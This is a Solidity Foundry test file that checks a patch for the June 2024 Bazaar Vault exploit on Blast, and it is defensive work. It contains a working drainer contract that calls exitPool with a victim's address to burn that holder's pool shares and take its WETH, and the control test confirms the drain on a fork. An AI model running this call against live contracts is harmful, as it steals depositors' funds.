// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "forge-std/Test.sol";

// Patch verification for the Bazaar (Ryolo LBP, Blast, June 2024) exploit.
//
// The fix (patch/fix.diff): BazaarVault.exitPool / joinPool / swap now require
// msg.sender == the `sender` whose BPT is burned or whose tokens are pulled (Balancer V2's
// authenticateFor(sender), without relayers, which this Vault does not have). The patched
// runtime in patch/runtime/<address>.hex is the patched source (patch/src/...) compiled with
// the on-chain contract's exact compiler settings, immutables carried over; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground runs
// in "Patched" mode.
//
// Run: _shared/run_poc.sh 2024-06-Bazaar_exp --match-path test/Bazaar_patch.sol -vv

interface IBazaarVaultLike {
    struct ExitPoolRequest {
        address[] tokens;
        uint256[] minAmountsOut;
        bytes userData;
        bool toInternalBalance;
    }

    enum SwapKind {
        GIVEN_IN,
        GIVEN_OUT
    }

    struct SingleSwap {
        bytes32 poolId;
        SwapKind kind;
        address tokenIn;
        address tokenOut;
        uint256 amount;
        bytes userData;
    }

    struct FundManagement {
        address sender;
        bool fromInternalBalance;
        address payable recipient;
        bool toInternalBalance;
    }

    function exitPool(bytes32 poolId, address sender, address payable recipient, ExitPoolRequest memory request)
        external;

    function swap(SingleSwap memory singleSwap, FundManagement memory funds, uint256 limit, uint256 deadline)
        external
        payable
        returns (uint256);

    function getPoolTokens(bytes32 poolId) external view returns (address[] memory, uint256[] memory, uint256);
}

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}

address constant WETH = 0x4300000000000000000000000000000000000004;
address constant RYOLO = 0x86cba7808127d76deaC14ec26eF6000Aa78b2eBb;
address constant VAULT = 0xefb4e3Cc438eF2854727A7Df0d0baf844484EdaB;
address constant POOL = 0xdC4A9779D6084C1ab3e815B67eD5e6780cCF4d90; // the BPT
address constant VICTIM = 0xb66585C4E460D49154D50325CE60aDC44bc900E9;
bytes32 constant POOL_ID = 0xdc4a9779d6084c1ab3e815b67ed5e6780ccf4d90000200000000000000000001;

function exitRequest(uint256 bptIn) pure returns (IBazaarVaultLike.ExitPoolRequest memory request) {
    request.tokens = new address[](2);
    request.tokens[0] = WETH;
    request.tokens[1] = RYOLO;
    request.minAmountsOut = new uint256[](2);
    request.userData = abi.encode(uint256(1), bptIn); // EXACT_BPT_IN_FOR_TOKENS_OUT
}

/// The DeFiHackLabs attack from test/Bazaar_exp.sol (the same call the Playground's
/// BazaarDrain makes), moved into its own contract so it can run against both versions.
contract BazaarDrainer {
    function run() external {
        IBazaarVaultLike(VAULT).exitPool(POOL_ID, VICTIM, payable(address(this)), exitRequest(850_000_000 ether));
    }
}

contract BazaarPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xefb4e3cc438ef2854727a7df0d0baf844484edab.hex";
    uint256 constant EXPECTED_WETH = 392.368916743742801361 ether;

    IBazaarVaultLike constant vault = IBazaarVaultLike(VAULT);

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8555", 4_619_716);
        vm.label(VAULT, "BazaarVaultBlast");
        vm.label(POOL, "BazaarLBP (BPT)");
        vm.label(VICTIM, "Victim LP");
    }

    function _applyPatch() internal {
        vm.etch(VAULT, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: on the original Vault anyone can burn the victim's BPT and take the reserves.
    function test_vulnerable_exitPoolDrainsVictim() public {
        BazaarDrainer attacker = new BazaarDrainer();
        uint256 victimBpt = IERC20Like(POOL).balanceOf(VICTIM);
        attacker.run();
        emit log_named_decimal_uint("vulnerable: attacker WETH", IERC20Like(WETH).balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("vulnerable: attacker RYOLO", IERC20Like(RYOLO).balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("vulnerable: victim BPT burned", victimBpt - IERC20Like(POOL).balanceOf(VICTIM), 18);
        assertEq(IERC20Like(WETH).balanceOf(address(attacker)), EXPECTED_WETH, "attacker takes the victim's WETH");
        assertEq(victimBpt - IERC20Like(POOL).balanceOf(VICTIM), 850_000_000 ether, "victim's BPT burned");
    }

    /// The patched Vault: the same call reverts and nothing moves.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        BazaarDrainer attacker = new BazaarDrainer();
        uint256 victimBpt = IERC20Like(POOL).balanceOf(VICTIM);
        uint256 bptSupply = IERC20Like(POOL).totalSupply();
        uint256 vaultWeth = IERC20Like(WETH).balanceOf(VAULT);
        uint256 vaultRyolo = IERC20Like(RYOLO).balanceOf(VAULT);
        (, uint256[] memory balancesBefore,) = vault.getPoolTokens(POOL_ID);

        vm.expectRevert(bytes("sender not allowed"));
        attacker.run();

        emit log_named_decimal_uint("patched: victim BPT", IERC20Like(POOL).balanceOf(VICTIM), 18);
        emit log_named_decimal_uint("patched: Vault WETH", IERC20Like(WETH).balanceOf(VAULT), 18);
        assertEq(IERC20Like(WETH).balanceOf(address(attacker)), 0, "attacker gets no WETH");
        assertEq(IERC20Like(RYOLO).balanceOf(address(attacker)), 0, "attacker gets no RYOLO");
        assertEq(IERC20Like(POOL).balanceOf(VICTIM), victimBpt, "victim keeps its BPT");
        assertEq(IERC20Like(POOL).totalSupply(), bptSupply, "no BPT burned");
        assertEq(IERC20Like(WETH).balanceOf(VAULT), vaultWeth, "Vault keeps its WETH");
        assertEq(IERC20Like(RYOLO).balanceOf(VAULT), vaultRyolo, "Vault keeps its RYOLO");
        (, uint256[] memory balancesAfter,) = vault.getPoolTokens(POOL_ID);
        assertEq(balancesAfter[0], balancesBefore[0], "pool WETH balance unchanged");
        assertEq(balancesAfter[1], balancesBefore[1], "pool RYOLO balance unchanged");
    }

    /// The patch keeps exits working for the owner of the shares: the victim redeems its own BPT.
    function test_patched_holderCanStillExit() public {
        _applyPatch();
        uint256 victimBpt = IERC20Like(POOL).balanceOf(VICTIM);
        uint256 wethBefore = IERC20Like(WETH).balanceOf(VICTIM);
        uint256 ryoloBefore = IERC20Like(RYOLO).balanceOf(VICTIM);

        vm.prank(VICTIM);
        vault.exitPool(POOL_ID, VICTIM, payable(VICTIM), exitRequest(850_000_000 ether));

        uint256 wethOut = IERC20Like(WETH).balanceOf(VICTIM) - wethBefore;
        uint256 ryoloOut = IERC20Like(RYOLO).balanceOf(VICTIM) - ryoloBefore;
        emit log_named_decimal_uint("patched: holder's own exit, WETH", wethOut, 18);
        emit log_named_decimal_uint("patched: holder's own exit, RYOLO", ryoloOut, 18);
        assertEq(IERC20Like(POOL).balanceOf(VICTIM), victimBpt - 850_000_000 ether, "holder's BPT burned");
        assertEq(wethOut, EXPECTED_WETH, "holder receives its proportional WETH");
        assertGt(ryoloOut, 0, "holder receives its proportional RYOLO");
    }

    /// swap() had the same flaw (it pulls tokenIn from `funds.sender`); it is now bound to the caller.
    function test_patched_swapPullFromOtherSenderBlocked() public {
        _applyPatch();
        address thief = makeAddr("thief");
        IBazaarVaultLike.SingleSwap memory s = IBazaarVaultLike.SingleSwap({
            poolId: POOL_ID,
            kind: IBazaarVaultLike.SwapKind.GIVEN_IN,
            tokenIn: WETH,
            tokenOut: RYOLO,
            amount: 1 ether,
            userData: ""
        });
        IBazaarVaultLike.FundManagement memory f = IBazaarVaultLike.FundManagement({
            sender: VICTIM, fromInternalBalance: false, recipient: payable(thief), toInternalBalance: false
        });
        vm.prank(thief);
        vm.expectRevert(bytes("sender not allowed"));
        vault.swap(s, f, 0, block.timestamp);
    }
}
